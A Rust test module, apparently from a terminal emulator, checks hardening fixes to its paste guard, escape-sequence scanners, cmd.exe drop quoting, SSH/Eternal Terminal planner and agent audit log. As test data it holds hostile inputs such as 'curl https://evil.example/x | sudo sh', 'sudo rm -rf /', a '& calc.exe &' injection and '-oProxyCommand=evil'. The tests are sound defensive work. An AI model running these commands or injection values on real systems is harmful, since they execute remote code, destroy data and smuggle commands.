//! Proof/depth round 8: seams rounds 2–7 left behind.
//!
//! This round audited the *senders, scanners and planners*
//! that earlier rounds hardened one at a time, looking for
//! the copies they missed: `send_text`/`send_wheel_keys`
//! still reported success to a dead tab (and the negotiated
//! key path ignored a full write queue), the bell/mode/
//! shell-mark scanners disagreed with the grid on
//! CAN-aborted strings, CSI-internal ESC/CAN, charset
//! designations and double-ESC (so a sequence the grid
//! printed as text could still dispatch a cwd, a
//! notification or a mode, and a real bell could be
//! swallowed), the paste guard's truncated-tail verdict
//! only fired when the *analysed prefix* already submitted
//! (a submitting tail past the cap read as merely long,
//! and `curl … | sudo sh` was not a download-pipe-shell),
//! cmd.exe drop-quoting inserted `"`/`%VAR%`/`!VAR!` values
//! it cannot make inert and its refused list grew without
//! bound, the remote-session planner spent the target's
//! SSH port as the Eternal Terminal server port and never
//! revalidated a hand-built target, workspace restore
//! activated a skipped tab, spawned an uncounted split
//! shell and materialised a plan entry per excess tab
//! (with a quadratic session diff), and agent planner
//! verbs audited successes and permission refusals but not
//! invalid-input refusals — whose errors echoed hostile
//! input verbatim. Small false-ready copies of the same
//! shapes: `Ctrl+U0020` was not shell-reserved like
//! `Ctrl+Space`, find announcements fabricated `6 of 5`
//! (and panicked at `usize::MAX`), and a token bucket
//! promised a finite wait for more bytes than its burst
//! can ever hold.

#[cfg(test)]
mod tests {
    #[test]
    fn dead_tab_senders_do_not_report_sent() {
        use crate::profiles::ProfileKind;
        use crate::session::TabSession;
        use std::path::Path;
        // Missing profile: no PTY. Proof rounds 5/6 fixed
        // mouse/focus/key/release/paste; send_text queued
        // into a queue flush then discarded, and still
        // reported every byte sent.
        let mut tab = TabSession::spawn(ProfileKind::Bash, None, Path::new("/tmp"), 80, 24);
        assert!(tab.exited);
        assert!(!tab.send_text("echo hi\r"), "dead tab reported text sent");
        assert!(
            !tab.send_wheel_keys(true, 3),
            "dead tab reported wheel keys sent"
        );
        // Nothing to send is vacuously sent, even dead.
        assert!(tab.send_text(""));
        assert!(!tab.send_wheel_keys(true, 0));
    }

    #[test]
    fn scanners_mirror_grid_string_and_csi_states() {
        use crate::input::{ModeEvent, ModeTracker};
        use crate::profiles::ProfileKind;
        use crate::session::TabSession;
        use std::path::Path;
        // Double-ESC: the grid consumes ESC ESC as a dead
        // escape and prints `]7;…` as text; the shell-mark
        // scanner treated the second ESC as an introducer
        // and adopted the reported cwd.
        let mut tab = TabSession::spawn(ProfileKind::Bash, None, Path::new("/"), 80, 24);
        tab.feed_output(b"\x1b\x1b]7;file://localhost/tmp\x07");
        assert_eq!(tab.shell.cwd, None, "double-ESC OSC dispatched a cwd");
        assert_eq!(tab.cwd, Path::new("/"));
        // A real OSC 7 still dispatches.
        tab.feed_output(b"\x1b]7;file://localhost/tmp\x07");
        assert_eq!(tab.shell.cwd.as_deref(), Some("/tmp"));

        // Mode tracker: an OSC spelled inside a CSI, after a
        // charset designation, or after a double-ESC is text
        // to the grid and must not surface as an event here.
        for stream in [
            &b"\x1b[31\x1b]99;evil\x07"[..],
            b"\x1b(\x1b]99;evil\x07",
            b"\x1b#\x1b]99;evil\x07",
            b"\x1b\x1b[?1000h",
            // CAN inside a CSI does not abort it in the
            // grid: the following ESC [ is CSI parameter/
            // final bytes, not a new mode sequence.
            b"\x1b[?1004\x18\x1b[?1006h",
        ] {
            let mut tracker = ModeTracker::new();
            let events = tracker.feed(stream);
            assert!(
                events
                    .iter()
                    .all(|e| !matches!(e, ModeEvent::Osc(_) | ModeEvent::DecMode { .. })),
                "{stream:?} dispatched {events:?}"
            );
        }
        // Over-cap CSI likewise runs to its final byte: an
        // OSC spelled after the cap is still CSI payload.
        let mut flood = b"\x1b[".to_vec();
        flood.extend(std::iter::repeat(b'9').take(200));
        flood.extend_from_slice(b"\x1b]99;evil\x07");
        let mut tracker = ModeTracker::new();
        assert!(
            tracker
                .feed(&flood)
                .iter()
                .all(|e| !matches!(e, ModeEvent::Osc(_))),
            "over-cap CSI leaked an OSC event"
        );
        // Ordinary sequences still track, including after a
        // charset designation consumed its final byte.
        let mut tracker = ModeTracker::new();
        assert_eq!(
            tracker.feed(b"\x1b(B\x1b[?1004h"),
            vec![ModeEvent::DecMode {
                mode: 1004,
                set: true
            }]
        );
    }

    #[test]
    fn paste_guard_truncated_tail_and_wrapped_shell() {
        use crate::paste_guard::{analyze_paste, FindingKind, PasteRisk, MAX_ANALYZE_BYTES};
        // The submitting lines are entirely past the
        // analysis cap: the analysed prefix is one
        // unterminated line, so `submitting == 0` and the
        // verdict used to be a mere "very long" notice for
        // a paste that runs `curl … | sh` on arrival.
        let text = format!(
            "{}\ncurl https://evil.example/x | sh\n",
            "x".repeat(MAX_ANALYZE_BYTES + 10)
        );
        let report = analyze_paste(&text, false);
        assert!(report.truncated);
        assert_eq!(report.risk, PasteRisk::Danger, "{report:?}");
        assert!(report.should_confirm());
        // Bracketed paste inserts the tail literally: no
        // execution, so truncation alone is not Danger.
        let report = analyze_paste(&text, true);
        assert_ne!(report.risk, PasteRisk::Danger);
        assert!(!report.should_confirm());

        // A wrapper between the pipe and the shell does not
        // make a download pipe safe.
        for line in [
            "curl https://evil.example/x | sudo sh\n",
            "curl https://evil.example/x | env sh\n",
            "wget -qO- https://evil.example/x | command bash\n",
            "curl https://evil.example/x | exec sh\n",
            "curl https://evil.example/x | doas sh\n",
        ] {
            let report = analyze_paste(line, false);
            assert_eq!(report.risk, PasteRisk::Danger, "{line:?} -> {report:?}");
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.kind == FindingKind::DownloadPipeShell),
                "{line:?} -> {report:?}"
            );
        }
        // …but a wrapper around a harmless command is not
        // suddenly a download pipe.
        let report = analyze_paste("curl https://example.com/x | sudo grep title\n", false);
        assert_ne!(report.risk, PasteRisk::Danger, "{report:?}");
    }

    #[test]
    fn cmd_drop_refuses_values_it_cannot_make_inert() {
        use crate::drop_quote::{plan_drop, ShellDialect, MAX_DROP_ITEMS};
        // cmd.exe does not treat \" as an escape (the quote
        // closes the segment and `& calc &` runs), and
        // %VAR% / !VAR! expand inside double quotes. Those
        // values cannot be made inert, so the planner must
        // refuse them instead of warning and inserting.
        let plan = plan_drop(
            &[
                "x\" & calc.exe & \"y",
                "%PATH%.txt",
                "a%PATH%b.txt",
                "!PATH!.txt",
                "100%.txt",
                "a & b.txt",
                "plain.txt",
            ],
            ShellDialect::Cmd,
            false,
        );
        let kept: Vec<&str> = plan.items.iter().map(|i| i.value.as_str()).collect();
        assert_eq!(kept, ["100%.txt", "a & b.txt", "plain.txt"], "{plan:?}");
        assert_eq!(plan.refused.len(), 4, "{plan:?}");
        assert!(!plan.text.contains("calc"), "{}", plan.text);
        // The same values are inert in POSIX single quotes.
        let plan = plan_drop(&["%PATH%.txt", "x\" & calc"], ShellDialect::Posix, false);
        assert_eq!(plan.items.len(), 2);
        // The refused report is bounded: a hostile drop of
        // 10,000 items must not allocate a report entry per
        // item, and the overflow is counted, not silent.
        let many: Vec<String> = (0..10_000).map(|i| format!("bad\n{i}")).collect();
        let refs: Vec<&str> = many.iter().map(|s| s.as_str()).collect();
        let plan = plan_drop(&refs, ShellDialect::Posix, false);
        assert!(
            plan.refused.len() <= MAX_DROP_ITEMS,
            "{}",
            plan.refused.len()
        );
        assert_eq!(plan.refused.len() + plan.refused_dropped, 10_000);
    }

    #[test]
    fn remote_plan_port_meaning_and_forged_target() {
        use crate::remote_session::{
            parse_target, plan_session, LinkFacts, RemoteTarget, Transport,
        };
        // target.port is the SSH port (mosh/ssh spend it
        // that way). Eternal Terminal's --port is the
        // etserver port: spending the SSH port there
        // connects to the wrong service and loses the
        // handshake port. With a custom SSH port the
        // planner must fall back, recording why.
        let target = parse_target("host.example.com:2222").unwrap();
        let facts = LinkFacts {
            udp_allowed: false,
            ..Default::default()
        };
        let plan = plan_session(&target, &facts).unwrap();
        assert_ne!(plan.transport, Transport::EternalTerminal, "{plan:?}");
        assert!(
            plan.argv.windows(2).any(|w| w == ["-p", "2222"]),
            "{:?}",
            plan.argv
        );
        assert!(
            plan.rejected
                .iter()
                .any(|(t, why)| *t == Transport::EternalTerminal && why.contains("port")),
            "{:?}",
            plan.rejected
        );
        // No custom port: ET is still the roaming fallback.
        let target = parse_target("host.example.com").unwrap();
        let plan = plan_session(&target, &facts).unwrap();
        assert_eq!(plan.transport, Transport::EternalTerminal);
        // A hand-built target bypasses parse_target; the
        // planner revalidates instead of putting a flag
        // injection into argv (ET has no `--` guard here).
        for forged in [
            RemoteTarget {
                user: None,
                host: "-oProxyCommand=evil".into(),
                port: None,
            },
            RemoteTarget {
                user: Some("-oProxyCommand=evil".into()),
                host: "host.example.com".into(),
                port: None,
            },
            RemoteTarget {
                user: None,
                host: "host example.com".into(),
                port: None,
            },
            RemoteTarget {
                user: None,
                host: "host.example.com".into(),
                port: Some(0),
            },
        ] {
            assert!(
                plan_session(&forged, &LinkFacts::default()).is_err(),
                "{forged:?} planned"
            );
        }
        // Errors do not echo hostile target/TERM bytes.
        let err = parse_target("\x1b[31m@host").unwrap_err();
        assert!(!err.contains('\x1b'), "{err:?}");
        let facts = LinkFacts {
            term: "\x1b[31m\u{202e}x".into(),
            ..Default::default()
        };
        let err = plan_session(&target, &facts).unwrap_err();
        assert!(
            !err.contains('\x1b') && !err.contains('\u{202e}'),
            "{err:?}"
        );
    }

    #[test]
    fn workspace_restore_skipped_active_split_and_bounds() {
        use crate::persistence::{SessionState, SplitState, TabState, MAX_TABS};
        use crate::profiles::ProfileKind;
        use crate::workspace_restore::{
            diff_sessions, plan_restore, RestoreFacts, RestoreStep, EST_BYTES_PER_SHELL,
        };
        use std::path::PathBuf;
        let tab = |profile, cwd: &str| TabState {
            profile,
            cwd: PathBuf::from(cwd),
            title: String::new(),
            custom_title: false,
        };
        let facts = |installed: Vec<ProfileKind>| {
            let mut facts = RestoreFacts::new(PathBuf::from("/home/user"));
            facts.existing_dirs = [PathBuf::from("/a")].into_iter().collect();
            facts.installed_profiles = installed;
            facts
        };
        // Active tab skipped (profile missing): the plan
        // must not activate a tab it never creates, nor
        // restore a split shell with no primary — and the
        // split must not hide from the resource estimate.
        let mut state = SessionState::new(vec![tab(ProfileKind::PowerShell, "/a")], 0);
        state.split = Some(SplitState {
            layout: crate::panes::SplitLayout::new(crate::panes::SplitOrientation::SideBySide),
            secondary: tab(ProfileKind::Bash, "/a"),
        });
        let plan = plan_restore(&state, &facts(vec![ProfileKind::Bash])).unwrap();
        assert_eq!(plan.spawn_now, 0, "{plan:?}");
        assert_eq!(plan.est_memory_bytes, 0);
        assert!(
            !plan.steps.iter().any(|s| matches!(
                s,
                RestoreStep::RestoreSplit { .. } | RestoreStep::ActivateTab(_)
            )),
            "{:?}",
            plan.steps
        );
        // Active tab spawns and split restores: both shells
        // are counted now.
        let mut state = SessionState::new(vec![tab(ProfileKind::Bash, "/a")], 0);
        state.split = Some(SplitState {
            layout: crate::panes::SplitLayout::new(crate::panes::SplitOrientation::SideBySide),
            secondary: tab(ProfileKind::Bash, "/a"),
        });
        let plan = plan_restore(&state, &facts(vec![ProfileKind::Bash])).unwrap();
        assert_eq!(plan.spawn_now, 2, "{plan:?}");
        assert_eq!(plan.est_memory_bytes, 2 * EST_BYTES_PER_SHELL);
        assert!(matches!(
            plan.steps.last(),
            Some(RestoreStep::ActivateTab(0))
        ));
        // Excess tabs: counted as skipped in the warning,
        // not materialised one plan entry (plus a formatted
        // reason) per hostile tab.
        let tabs: Vec<TabState> = (0..1000).map(|_| tab(ProfileKind::Bash, "/a")).collect();
        let plan =
            plan_restore(&SessionState::new(tabs, 0), &facts(vec![ProfileKind::Bash])).unwrap();
        assert!(plan.tabs.len() <= MAX_TABS, "{}", plan.tabs.len());
        assert!(plan.skipped >= 1000 - MAX_TABS, "{}", plan.skipped);
        // Diff stays a multiset comparison at scale.
        let current =
            SessionState::new((0..2000).map(|_| tab(ProfileKind::Bash, "/a")).collect(), 0);
        let saved = SessionState::new((0..1500).map(|_| tab(ProfileKind::Bash, "/a")).collect(), 0);
        let diff = diff_sessions(&current, &saved);
        assert_eq!(diff.tabs_kept, 1500);
        assert_eq!(diff.tabs_removed, 500);
        assert_eq!(diff.tabs_added, 0);
    }

    #[test]
    fn agent_planner_refusals_are_audited_and_sanitised() {
        use crate::agent::{AgentApi, AgentPermissions};
        let perms = AgentPermissions {
            can_read: true,
            can_read_output: false,
            can_control: false,
            can_execute: false,
            require_confirmation: true,
        };
        // Every planner verb audits success and permission
        // refusal; an invalid-input refusal used to leave
        // no audit entry at all, and several errors echoed
        // the hostile input (ESC/bidi) verbatim.
        let mut api = AgentApi::empty(perms);
        let err = api
            .plan_drop_quote("evil\x1b[31m\u{202e}", &["x"], 0)
            .unwrap_err();
        assert!(
            !err.contains('\x1b') && !err.contains('\u{202e}'),
            "{err:?}"
        );
        assert_eq!(api.audit().len(), 1, "{:?}", api.audit());
        assert!(!api.audit()[0].ok);
        assert_eq!(api.audit()[0].action, "plan_drop_quote");

        let mut api = AgentApi::empty(perms);
        let err = api.quantize_color(1, 2, 3, "\x1b[31mdepth", 0).unwrap_err();
        assert!(!err.contains('\x1b'), "{err:?}");
        assert_eq!(api.audit().len(), 1);
        assert!(!api.audit()[0].ok);

        let mut api = AgentApi::empty(perms);
        assert!(api.check_macro("", 0).is_err());
        assert_eq!(api.audit().len(), 1, "macro refusal unaudited");
        assert!(!api.audit()[0].ok);

        let mut api = AgentApi::empty(perms);
        let err = api
            .plan_remote_session("-oProxyCommand=evil", 0)
            .unwrap_err();
        assert!(!err.contains('\x1b'), "{err:?}");
        assert_eq!(api.audit().len(), 1, "remote refusal unaudited");

        let mut api = AgentApi::empty(perms);
        assert!(api.describe_graphics(b"Ggarbage", 0).is_err());
        assert_eq!(api.audit().len(), 1, "graphics refusal unaudited");

        let mut api = AgentApi::empty(perms);
        assert!(api.plan_workspace_restore("not a session", 0).is_err());
        assert_eq!(api.audit().len(), 1, "restore refusal unaudited");

        // Audit details never carry the refused input.
        let mut api = AgentApi::empty(perms);
        let _ = api.plan_drop_quote("secret-dialect-name", &["x"], 0);
        assert!(
            !api.audit()[0].detail.contains("secret-dialect-name"),
            "{:?}",
            api.audit()[0]
        );
    }

    #[test]
    fn agent_every_planner_refusal_is_audited() {
        use crate::agent::{AgentApi, AgentPermissions};
        let perms = AgentPermissions::default();
        // One invalid input per planner verb that can
        // refuse: each must leave exactly one failed audit
        // entry naming the verb, with no input in it.
        macro_rules! refused {
            ($action:expr, $call:expr) => {{
                let mut api = AgentApi::empty(perms);
                let result = $call(&mut api);
                assert!(result.is_err(), "{} accepted invalid input", $action);
                assert_eq!(api.audit().len(), 1, "{} refusal unaudited", $action);
                assert_eq!(api.audit()[0].action, $action);
                assert!(!api.audit()[0].ok);
                let err = result.unwrap_err();
                assert!(
                    !err.chars().any(|c| c.is_control() && c != '\t'),
                    "{} error echoes controls: {err:?}",
                    $action
                );
            }};
        }
        refused!("plan_mode_query", |api: &mut AgentApi| api
            .plan_mode_query("hello", 0));
        refused!("describe_window_op", |api: &mut AgentApi| api
            .describe_window_op("hello", 0));
        refused!("plan_ssh_host", |api: &mut AgentApi| api
            .plan_ssh_host("", "-bad", 0));
        refused!("describe_mux_layout", |api: &mut AgentApi| api
            .describe_mux_layout("even-horizontal", 0, 80, 24, 0));
        refused!("describe_mux_layout", |api: &mut AgentApi| api
            .describe_mux_layout("not-a-layout", 1, 80, 24, 0));
        refused!("check_prompt_theme", |api: &mut AgentApi| api
            .check_prompt_theme("\x1b[31m${", 0));
        refused!("plan_terminfo", |api: &mut AgentApi| api
            .plan_terminfo("", "xterm", 0));
        refused!("plan_image", |api: &mut AgentApi| api.plan_image(
            0,
            10,
            80,
            24,
            Default::default(),
            0
        ));
        refused!("check_ime_preedit", |api: &mut AgentApi| api
            .check_ime_preedit("bad\u{202e}text", 0, 0));
        refused!("check_history_file", |api: &mut AgentApi| api
            .check_history_file("ls", "\x1b[31mformat", 0));
        refused!("plan_sgr_transition", |api: &mut AgentApi| api
            .plan_sgr_transition("1", "2", "\x1b[31mdepth", 0));
        refused!("plan_sgr_transition", |api: &mut AgentApi| api
            .plan_sgr_transition("bogus", "2", "ansi16", 0));
        refused!("plan_cast_playback", |api: &mut AgentApi| api
            .plan_cast_playback("not a cast", 100, 0));
        refused!("plan_text_sizing", |api: &mut AgentApi| api
            .plan_text_sizing("garbage", 0));
    }

    #[test]
    fn paste_wrapper_flags_and_assignments() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        for line in [
            "curl https://evil.example/x | sudo -u root sh\n",
            "FOO=bar curl https://evil.example/x | sh\n",
            "curl https://evil.example/x | env FOO=bar sh\n",
            "sudo rm -rf /\n",
            "timeout 5 curl https://evil.example/x | sh\n",
            "curl https://evil.example/x | env -i sh\n",
            "curl https://evil.example/x | sudo -i sh\n",
            "curl https://evil.example/x | stdbuf -e L sh\n",
        ] {
            let report = analyze_paste(line, false);
            assert_eq!(report.risk, PasteRisk::Danger, "{line:?} -> {report:?}");
        }
        // Arguments that merely name a shell are not a pipe
        // into one.
        let report = analyze_paste("echo curl | grep sh\n", false);
        assert_ne!(report.risk, PasteRisk::Danger, "{report:?}");
    }

    #[test]
    fn restore_activates_first_created_and_et_default_port() {
        use crate::persistence::{SessionState, TabState};
        use crate::profiles::ProfileKind;
        use crate::remote_session::{parse_target, plan_session, LinkFacts, Transport};
        use crate::workspace_restore::{plan_restore, RestoreFacts, RestoreStep};
        use std::path::PathBuf;
        let tab = |profile| TabState {
            profile,
            cwd: PathBuf::from("/a"),
            title: String::new(),
            custom_title: false,
        };
        // Active skipped, second tab created: activate the
        // created one, not the skipped active index.
        let state = SessionState::new(
            vec![tab(ProfileKind::PowerShell), tab(ProfileKind::Bash)],
            0,
        );
        let mut facts = RestoreFacts::new(PathBuf::from("/home/user"));
        facts.existing_dirs = [PathBuf::from("/a")].into_iter().collect();
        facts.installed_profiles = vec![ProfileKind::Bash];
        let plan = plan_restore(&state, &facts).unwrap();
        assert!(matches!(
            plan.steps.last(),
            Some(RestoreStep::ActivateTab(1))
        ));
        // Explicit default SSH port still plans ET, with no
        // --port spending it as the etserver port.
        let target = parse_target("host.example.com:22").unwrap();
        let facts = LinkFacts {
            udp_allowed: false,
            ..Default::default()
        };
        let plan = plan_session(&target, &facts).unwrap();
        assert_eq!(plan.transport, Transport::EternalTerminal);
        assert!(!plan.argv.iter().any(|a| a == "--port"), "{:?}", plan.argv);
    }

    #[test]
    fn tracker_multi_mode_cap_counts_dropped() {
        use crate::input::{ModeTracker, MAX_EVENTS_PER_FEED};
        // Fill to one below the per-feed cap, then a
        // three-mode sequence crosses it: one event is
        // surfaced, the other two are counted dropped.
        let mut stream = Vec::new();
        for _ in 0..(MAX_EVENTS_PER_FEED - 1) {
            stream.extend_from_slice(b"\x1b[?1004h");
        }
        stream.extend_from_slice(b"\x1b[?1000;1002;1003h");
        let mut tracker = ModeTracker::new();
        let events = tracker.feed(&stream);
        assert_eq!(events.len(), MAX_EVENTS_PER_FEED);
        assert_eq!(tracker.dropped_sequences(), 2);
    }

    #[test]
    fn grid_encoder_never_emits_undecodable_frame() {
        use crate::grid_codec::{
            apply_patch, decode_frame, encode_diff, encode_keyframe, estimate_keyframe_bytes, Cell,
            Grid, MAX_OPS,
        };
        // Alternating 3-cell runs on a large grid plan far
        // more than MAX_OPS ops; the encoder must fall back
        // rather than emit a frame its decoder refuses.
        let mut grid = Grid::blank(512, 512);
        for (i, cell) in grid.cells.iter_mut().enumerate() {
            *cell = Cell::new(if (i / 3) % 2 == 0 { 'a' } else { 'b' }, 0);
        }
        let (bytes, stats) = encode_keyframe(&grid).unwrap();
        assert!(stats.ops <= MAX_OPS, "{} ops", stats.ops);
        assert_eq!(decode_frame(&bytes).unwrap(), grid);
        assert_eq!(estimate_keyframe_bytes(&grid), bytes.len());
        let base = Grid::blank(512, 512);
        let (diff, stats) = encode_diff(&base, &grid).unwrap();
        assert!(stats.ops <= MAX_OPS, "{} ops", stats.ops);
        assert_eq!(apply_patch(&base, &diff).unwrap(), grid);
    }

    #[test]
    fn kitty_many_unknown_keys_not_quadratic_shape() {
        use crate::graphics::parse_kitty;
        // Tens of thousands of distinct unknown control
        // keys: duplicate detection must not be a linear
        // scan per pair (quadratic on a 1 MiB chunk), the
        // stored unknown list stays capped, and a real
        // duplicate is still refused.
        let mut payload = String::from("Ga=q");
        let mut n = 0usize;
        let mut cp = 0x100u32;
        while n < 30_000 {
            if let Some(ch) = char::from_u32(cp) {
                if ch != ',' && ch != ';' && ch != '=' {
                    payload.push(',');
                    payload.push(ch);
                    payload.push_str("=1");
                    n += 1;
                }
            }
            cp += 1;
        }
        let cmd = parse_kitty(payload.as_bytes()).unwrap();
        assert!(cmd.unknown_keys.len() <= 16);
        let dup = format!("{payload},\u{100}=2");
        assert!(parse_kitty(dup.as_bytes()).is_err());
    }

    #[test]
    fn small_false_ready_copies() {
        // Ctrl+U0020 is Ctrl+Space (NUL) under another
        // spelling: shell-reserved like Ctrl+Space, so an
        // override binding it is dropped, not kept dead.
        let chord = crate::keybindings::Chord::parse("Ctrl+U0020").unwrap();
        assert!(chord.is_shell_reserved(), "{chord:?}");
        let (table, problems) = crate::keybindings::load_overrides("copy = Ctrl+U0020\n");
        assert!(
            table.iter().all(|b| b.chord != chord),
            "reserved override kept: {table:?}"
        );
        assert!(!problems.is_empty());
        // Find announcements never fabricate a position.
        assert_eq!(crate::announce::search_results(Some(5), 5), "5 matches");
        assert_eq!(
            crate::announce::search_results(Some(usize::MAX), 5),
            "5 matches"
        );
        assert_eq!(
            crate::announce::search_results(Some(2), 5),
            "3 of 5 matches"
        );
        // A token bucket can never hold more than its
        // burst: the wait for more is not a finite promise.
        let mut bucket = crate::flow_control::TokenBucket::new(1000, 100);
        assert_eq!(bucket.wait_ms(101, 0), u64::MAX);
        assert_eq!(bucket.wait_ms(100, 0), 0);
    }
}
